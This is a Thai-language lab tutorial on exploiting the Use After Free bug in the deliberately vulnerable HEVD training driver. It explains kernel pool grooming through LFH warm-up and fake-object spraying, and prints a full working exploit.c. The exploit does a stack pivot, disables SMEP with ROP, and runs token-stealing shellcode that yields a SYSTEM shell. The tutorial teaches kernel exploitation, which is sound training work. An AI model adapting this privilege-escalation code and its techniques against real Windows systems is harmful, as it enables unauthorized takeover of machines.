---
title: "HEVD: Use After Free"
order: 40
draft: true
description: Use After Free ใน Kernel Pool แย่ง chunk ที่ถูก free ด้วย object ปลอม แล้วให้ Kernel เรียก Callback ของเรา
credit:
  title: HackSys Extreme Vulnerable Driver
  url: https://github.com/hacksysteam/HackSysExtremeVulnerableDriver
  author: HackSys Team
cover: /images/pwnbook/windows/kernel-stack-based/hevd-use-after-free/cover.png
downloads:
  - name: win-hevd-use-after-free.zip
    url: /downloads/pwnbook/windows/win-hevd-use-after-free.zip
author:
  name: Vicxyle
  url: https://github.com/accuratelyzVicxyle
---

> โจทย์ในบทนี้มาจาก [HackSys Extreme Vulnerable Driver (HEVD)](https://github.com/hacksysteam/HackSysExtremeVulnerableDriver) ของ [HackSys Team](https://hacksys.io/) ครับ

# บทนำ

บทนี้คือการเอา 3 บทมารวมกันครับ

- บัค: `Use After Free` แบบเดียวกับ [ฝั่ง User](/pwnbook/windows/heap-based/use-after-free/)
- สนาม: `Pool` จากบท [Introduction to Kernel Pool](/pwnbook/windows/kernel-fundamental/introduction-to-kernel-pool/)
- ท่าจบ: `Stack Pivot` จากบท [Type Confusion](/pwnbook/windows/kernel-stack-based/hevd-type-confusion/)

เพราะฉะนั้นแล้วถ้ายังไม่ได้อ่าน 3 บทนั้น แนะนำให้กลับไปอ่านก่อนนะครับ

----
# ช่องโหว่

source อยู่ในไฟล์ [UseAfterFreeNonPagedPool.c](https://github.com/hacksysteam/HackSysExtremeVulnerableDriver/blob/master/Driver/HEVD/Windows/UseAfterFreeNonPagedPool.c) รอบนี้มี `IOCTL` 4 ตัวทำงานร่วมกัน

| `IOCTL` | function | ทำอะไร |
|:---|:---|:---|
| `0x222013` | `AllocateUaFObjectNonPagedPool` | สร้าง object แล้วเก็บ pointer ไว้ในตัวแปร global |
| `0x222017` | `UseUaFObjectNonPagedPool` | เรียก `Callback` ของ object |
| `0x22201B` | `FreeUaFObjectNonPagedPool` | `free` object |
| `0x22201F` | `AllocateFakeObjectNonPagedPool` | สร้าง object อีกแบบ ขนาดเท่ากัน โดย **copy ข้อมูลจากเรา** ลงไป |

```c title="UseAfterFreeNonPagedPool.c (ตัดมาบางส่วน)" {3,7,13,18,19,25,31}
typedef struct _USE_AFTER_FREE_NON_PAGED_POOL
{
    FunctionPointer Callback;                   // +0x00
    CHAR Buffer[0x54];                          // +0x08
} USE_AFTER_FREE_NON_PAGED_POOL;

PUSE_AFTER_FREE_NON_PAGED_POOL g_UseAfterFreeObjectNonPagedPool = NULL;

NTSTATUS AllocateUaFObjectNonPagedPool(VOID)
{
    UseAfterFree = ExAllocatePoolWithTag(NonPagedPool, sizeof(USE_AFTER_FREE_NON_PAGED_POOL), POOL_TAG);
    UseAfterFree->Callback = &UaFObjectCallbackNonPagedPool;
    g_UseAfterFreeObjectNonPagedPool = UseAfterFree;                // [1]
}

NTSTATUS FreeUaFObjectNonPagedPool(VOID)
{
    ExFreePoolWithTag((PVOID)g_UseAfterFreeObjectNonPagedPool, (ULONG)POOL_TAG);
    // [2] version ที่ปลอดภัยจะมี: g_UseAfterFreeObjectNonPagedPool = NULL;
}

NTSTATUS UseUaFObjectNonPagedPool(VOID)
{
    if (g_UseAfterFreeObjectNonPagedPool->Callback)
        g_UseAfterFreeObjectNonPagedPool->Callback();               // [3]
}

NTSTATUS AllocateFakeObjectNonPagedPool(_In_ PFAKE_OBJECT_NON_PAGED_POOL UserFakeObject)
{
    KernelFakeObject = ExAllocatePoolWithTag(NonPagedPool, sizeof(FAKE_OBJECT_NON_PAGED_POOL), POOL_TAG);
    RtlCopyMemory((PVOID)KernelFakeObject, (PVOID)UserFakeObject, sizeof(FAKE_OBJECT_NON_PAGED_POOL));   // [4]
}
```

- `[1]` pointer ของ object ถูกเก็บไว้ในตัวแปร global
- `[2]` `free` แล้ว **ไม่ได้ล้าง pointer** มันเลยกลายเป็น `Dangling Pointer`
- `[3]` `Use` ยังเรียก `Callback` ผ่าน pointer ตัวนั้นได้
- `[4]` object ปลอมขนาดเท่ากันเป๊ะ (`0x58`) และ ข้อมูลทั้งก้อนมาจากเรา

สูตรเดิมเลยครับ

```flow title="Use After Free"
+ Allocate | สร้าง object | `g_UseAfterFreeObjectNonPagedPool` → chunk A
! Free | free chunk A | pointer ยังชี้ที่ chunk A อยู่
* Allocate Fake | ขอ chunk ขนาดเดิม | ถ้าได้ chunk A กลับมา ข้อมูลของเราจะไปทับ `Callback`
! Use | `Callback()` | `Kernel` `call` ไปที่ 8 bytes แรกของ object ปลอม
```

# แย่ง chunk ให้ได้

ฝั่ง User ตอนที่ `LFH` ยังไม่ทำงาน `free` แล้ว `malloc` ขนาดเดิมก็ได้ที่เดิมทันที แต่จากบท `Pool` เรารู้แล้วว่าใน `Kernel` มันไม่ง่ายแบบนั้น

- ถ้า object อยู่ใน `VS` `free` แล้วมันจะถูกพักไว้ ยังไม่ว่างจริง ขอใหม่กี่รอบก็ไม่ได้ที่เดิม
- ถ้า object อยู่ใน `LFH` ที่เดิมว่างทันที แต่ `LFH` **เลือกช่องแบบสุ่ม** ขอครั้งเดียวอาจไม่โดน

เพราะฉะนั้นแล้วแผนของเราคือ

1. **ปลุก `LFH`** ของขนาดนี้ก่อน ด้วยการสร้าง object ปลอมเยอะ ๆ (`0x400` ตัว)
2. `Allocate` แล้ว `Free` object จริง (ตอนนี้มันจะมาจาก `LFH` แล้ว)
3. **Spray** object ปลอมอีก `0x100` ตัว ให้ตัวใดตัวหนึ่งไปตกช่องที่เพิ่งว่าง
4. `Use`

> [!NOTE]
> object ปลอมที่ spray ไปจะค้างอยู่ใน `Pool` ตลอดจนกว่าจะปิดเครื่องนะครับ เพราะ `HEVD` ไม่มี `IOCTL` สำหรับ `free` มัน (memory leak) สำหรับ lab ไม่เป็นไร แต่ exploit จริงต้องเก็บกวาดด้วย

> 🤔 "ถ้า spray แล้วไม่โดนล่ะ ?"

ไม่เป็นไรครับ และ นี่คือข้อดีของโจทย์นี้ ถ้าไม่มีใครมาทับ ข้อมูลเก่าของ object ก็ยังอยู่ครบ (จากบท `Pool` เราเห็นแล้วว่า `free` ไม่ได้ล้าง หรือ เขียนทับส่วนข้อมูล) `Callback` ก็ยังชี้ไปที่ function เดิมของ `HEVD` กด `Use` ไปก็แค่เรียก function เดิม ไม่จอฟ้า เราเลยวนลองใหม่ได้จนกว่าจะสำเร็จ

# Object ปลอม

```memory
id: uaf-chunk
title: chunk เดียวกัน ก่อน และ หลัง
caption: `Allocate` : `HEVD` สร้าง object แล้วเก็บ address ไว้ในตัวแปร global
[HEVD]
g_UseAfterFreeObjectNonPagedPool | ชี้ไป chunk
[chunk ขนาด 0x60]
Callback | UaFObjectCallbackNonPagedPool | +0x00
Buffer   | "A" x 0x54                    | +0x08
g_UseAfterFreeObjectNonPagedPool -> Callback
--- `Free` : chunk ถูกคืนให้ `Pool` แต่ pointer ยังอยู่ และ ข้อมูลข้างในก็ยังอยู่ครบ
Callback .. Buffer #dim
g_UseAfterFreeObjectNonPagedPool = ชี้ไป chunk (ค้าง) #red
g_UseAfterFreeObjectNonPagedPool -> Callback #red
--- `Allocate Fake` : spray object ปลอมขนาดเท่ากัน จนมีตัวหนึ่งได้ chunk นี้ไป
Callback = mov esp, 0x440f41c1 ; ret #red
Buffer = "B" x 0x50 #gold
--- `Use` : `HEVD` `call` ช่อง `Callback` ผ่าน pointer ที่ค้างอยู่ กลายเป็นกระโดดไป gadget ของเรา
Callback #green
```

8 bytes แรกเราใส่ gadget pivot ตัวเดิมจากบท `Type Confusion` ครับ เพราะสถานการณ์เหมือนกันทุกอย่าง **ได้ `call` 1 ครั้ง ไม่ได้คุม stack**

ที่เหลือ (stack ปลอม, `ROP` ปิด `SMEP`, shellcode, การไล่หา `rsp` เดิม) ยกมาทั้งชุด เปลี่ยนแค่อย่างเดียวคือ `Return Address` ที่ shellcode ต้องไล่หา เพราะรอบนี้คนที่ `call` เราคือ function อื่น

```text title="WinDbg"
HEVD!UseUaFObjectNonPagedPool+0x82:
ffd1            call    rcx
HEVD!UseUaFObjectNonPagedPool+0x84:                 <- Return Address = HEVD + 0x87cf4
33db            xor     ebx,ebx
```

# Exploit

```c title="exploit.c" {112-114,116-117,122-125}
// exploit.c : HEVD Use After Free (NonPagedPool) + Stack Pivot (Windows Server 2022 build 20348)
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <windows.h>
#include <psapi.h>

#define IOCTL_ALLOCATE_UAF   0x222013
#define IOCTL_USE_UAF        0x222017
#define IOCTL_FREE_UAF       0x22201B
#define IOCTL_ALLOCATE_FAKE  0x22201F

#define PIVOT         0x2ccaf0          // mov esp, 0x440f41c1 ; ret
#define FAKE_STACK    0x440f41c1
#define POP_RCX_RET   0x21e64d          // pop rcx ; ret
#define MOV_CR4_RCX   0x3b0c37          // mov cr4, rcx ; ret
#define CR4_SMEP_OFF  0x2506f8
#define CR4_ORIGINAL  0x3506f8
#define HEVD_RETURN   0x87cf4           // HEVD!UseUaFObjectNonPagedPool+0x84

typedef unsigned long long u64;

unsigned char shellcode[] = {
    0x65, 0x48, 0x8b, 0x04, 0x25, 0x88, 0x01, 0x00, 0x00,   // mov rax, gs:[0x188]      ; _KTHREAD
    0x48, 0x89, 0xc2,                                       // mov rdx, rax
    0x48, 0x8b, 0x80, 0xb8, 0x00, 0x00, 0x00,               // mov rax, [rax+0xb8]      ; _EPROCESS ของเรา
    0x49, 0x89, 0xc0,                                       // mov r8, rax
    0x48, 0x8b, 0x80, 0x48, 0x04, 0x00, 0x00,               // mov rax, [rax+0x448]     ; ActiveProcessLinks
    0x48, 0x2d, 0x48, 0x04, 0x00, 0x00,                     // sub rax, 0x448
    0x48, 0x83, 0xb8, 0x40, 0x04, 0x00, 0x00, 0x04,         // cmp qword [rax+0x440], 4 ; PID 4 ?
    0x75, 0xe9,                                             // jne -> วนต่อ
    0x48, 0x8b, 0x88, 0xb8, 0x04, 0x00, 0x00,               // mov rcx, [rax+0x4b8]     ; Token ของ System
    0x80, 0xe1, 0xf0,                                       // and cl, 0xf0
    0x49, 0x89, 0x88, 0xb8, 0x04, 0x00, 0x00,               // mov [r8+0x4b8], rcx      ; ใส่ให้ Process เรา
    0x48, 0x8b, 0x52, 0x28,                                 // mov rdx, [rdx+0x28]      ; --- หา stack เดิม ---
    0x48, 0xb9, 0, 0, 0, 0, 0, 0, 0, 0,                     // mov rcx, <Return Address ใน HEVD>
    0x48, 0x83, 0xea, 0x08,                                 // sub rdx, 8
    0x48, 0x39, 0x0a,                                       // cmp [rdx], rcx
    0x75, 0xf7,                                             // jne -> ไล่ลงไปเรื่อย ๆ
    0x48, 0x89, 0xd4,                                       // mov rsp, rdx             ; กลับมาใช้ stack ของ Kernel
    0x48, 0xb9, 0, 0, 0, 0, 0, 0, 0, 0,                     // mov rcx, <CR4 เดิม>
    0x48, 0xba, 0, 0, 0, 0, 0, 0, 0, 0,                     // mov rdx, <mov cr4, rcx ; ret>
    0xff, 0xe2                                              // jmp rdx
};

u64 driver_base(const char *name) {
    LPVOID drivers[1024];
    DWORD  needed;
    char   base_name[260];
    EnumDeviceDrivers(drivers, sizeof(drivers), &needed);
    for (DWORD i = 0; i < needed / sizeof(LPVOID); i++) {
        GetDeviceDriverBaseNameA(drivers[i], base_name, sizeof(base_name));
        if (!_stricmp(base_name, name)) return (u64)drivers[i];
    }
    return 0;
}

HANDLE h;
char   fake[0x58];                      // ขนาดเท่ากับ object จริง

void ioctl(DWORD code, void *in, DWORD len) {
    DWORD ret;
    DeviceIoControl(h, code, in, len, NULL, 0, &ret, NULL);
}

void spray(int count) {
    for (int i = 0; i < count; i++)
        ioctl(IOCTL_ALLOCATE_FAKE, fake, sizeof(fake));
}

int is_system(void) {
    HANDLE token;
    char   info[256];
    DWORD  len;
    OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &token);
    GetTokenInformation(token, TokenUser, info, sizeof(info), &len);
    CloseHandle(token);
    return IsWellKnownSid(((TOKEN_USER *)info)->User.Sid, WinLocalSystemSid);
}

int main(int argc, char **argv) {
    SetThreadAffinityMask(GetCurrentThread(), 1);           // อยู่บน CPU เดียวตลอด

    u64 nt   = driver_base("ntoskrnl.exe");
    u64 hevd = driver_base("HEVD.sys");
    printf("[+] nt base    = %llx\n", nt);
    printf("[+] HEVD base  = %llx\n", hevd);

    // shellcode + stack ปลอม เหมือนบท Type Confusion ทุกอย่าง
    char *sc = VirtualAlloc(NULL, 0x1000, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
    *(u64 *)(shellcode + 0x44) = hevd + HEVD_RETURN;
    *(u64 *)(shellcode + 0x5a) = CR4_ORIGINAL;
    *(u64 *)(shellcode + 0x64) = nt + MOV_CR4_RCX;
    memcpy(sc, shellcode, sizeof(shellcode));

    char *page = VirtualAlloc((LPVOID)0x440f0000, 0x10000, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE);
    if (!page) { puts("[-] cannot map fake stack"); return 1; }
    memset(page, 0, 0x10000);
    VirtualLock(page, 0x10000);

    u64 *rop = (u64 *)FAKE_STACK;
    rop[0] = nt + POP_RCX_RET;
    rop[1] = CR4_SMEP_OFF;
    rop[2] = nt + MOV_CR4_RCX;
    rop[3] = (u64)sc;

    h = CreateFileA("\\\\.\\HackSysExtremeVulnerableDriver",
                    GENERIC_READ | GENERIC_WRITE, 0, NULL,
                    OPEN_EXISTING, 0, NULL);
    if (h == INVALID_HANDLE_VALUE) { puts("[-] open failed"); return 1; }

    // [1] object ปลอม: 8 bytes แรก (Callback) = gadget pivot
    memset(fake, 'B', sizeof(fake));
    *(u64 *)fake = nt + PIVOT;

    // [2] ปลุก LFH ของขนาดนี้ให้ตื่นก่อน
    spray(0x400);
    puts("[+] LFH warmed up");

    int tries = 0;
    while (!is_system()) {
        ioctl(IOCTL_ALLOCATE_UAF, NULL, 0);                 // [3] สร้าง object
        ioctl(IOCTL_FREE_UAF, NULL, 0);                     // [4] free (pointer ยังค้างอยู่)
        spray(0x100);                                       // [5] แย่ง chunk นั้นด้วย object ปลอม
        ioctl(IOCTL_USE_UAF, NULL, 0);                      // [6] เรียก Callback
        tries++;
    }

    printf("[+] got SYSTEM after %d tries\n", tries);
    system(argc > 1 ? argv[1] : "cmd.exe");
    return 0;
}
```

![system](/images/pwnbook/windows/kernel-stack-based/hevd-use-after-free/uaf-system.png "ได้ SYSTEM ในรอบแรก")

`nt authority\system` ครับ ^^

แล้วลองไปดูใน `WinDbg` ว่า pointer ที่ค้างอยู่ตอนนี้ชี้ไปที่อะไร

![windbg](/images/pwnbook/windows/kernel-stack-based/hevd-use-after-free/uaf-windbg.png "g_UseAfterFreeObjectNonPagedPool หลัง exploit")

`HEVD` ยังคิดว่านี่คือ object ของมันอยู่เลยครับ แต่ `Callback` กลายเป็น `nt!MiObtainDynamicVa+0x770` (gadget pivot ของเรา) และ ข้างหลังเป็น `42424242` ไปแล้ว

## ถ้าไม่ปลุก LFH ก่อน

ผมลองเอาบรรทัด `spray(0x400)` ออก แล้วรันบนเครื่องที่เพิ่งเปิดใหม่ ๆ ดูครับ

```text
[+] got SYSTEM after 2 tries
```

รอบแรกพลาด เพราะ object ตัวแรกยังมาจาก `VS` (`free` แล้วไม่ว่างจริง) แต่ไม่จอฟ้า และ การ spray `0x100` ตัวในรอบแรกนั่นแหละที่ไปปลุก `LFH` ให้เอง รอบสองเลยสำเร็จ ส่วน version ที่ปลุกก่อนได้ตั้งแต่รอบแรกทั้ง 2 ครั้งที่ผมรัน

# ในโลกจริง

| ใน `HEVD` | ของจริง |
|:---|:---|
| object อยู่ใน `NonPagedPool` | เกือบทั้งหมดอยู่ใน `NonPagedPoolNx` หรือ `PagedPool` |
| มี `IOCTL` สร้าง object ปลอมให้ | ต้องหา object ของ Windows ที่ขนาดเท่ากัน และ ใส่ข้อมูลได้เอง มา spray (เช่น buffer ของ `Named Pipe`) |
| pointer ค้างอยู่ในตัวแปร global เรียกใช้ตอนไหนก็ได้ | ส่วนใหญ่เป็น race ต้อง `free` และ ใช้ ให้ทันกันในช่วงเวลาสั้น ๆ |
| object มี function pointer อยู่ตัวแรกเลย | อาจได้แค่เขียนทับข้อมูลบางอย่าง แล้วต้องเปลี่ยนมันเป็น `Arbitrary Read/Write` ต่อ |

`HEVD` มีโจทย์เดียวกันแบบ `NonPagedPoolNx` ให้ด้วยครับ (`IOCTL` `0x222053` ถึง `0x22205F`) แนวคิดเดียวกัน ลองเอาไปทำเป็นการบ้านดูได้ครับ

ไฟล์ทั้งหมดอยู่ใน `win-hevd-use-after-free.zip` ด้านบนนะครับ

ประมาณนี้ครับ!
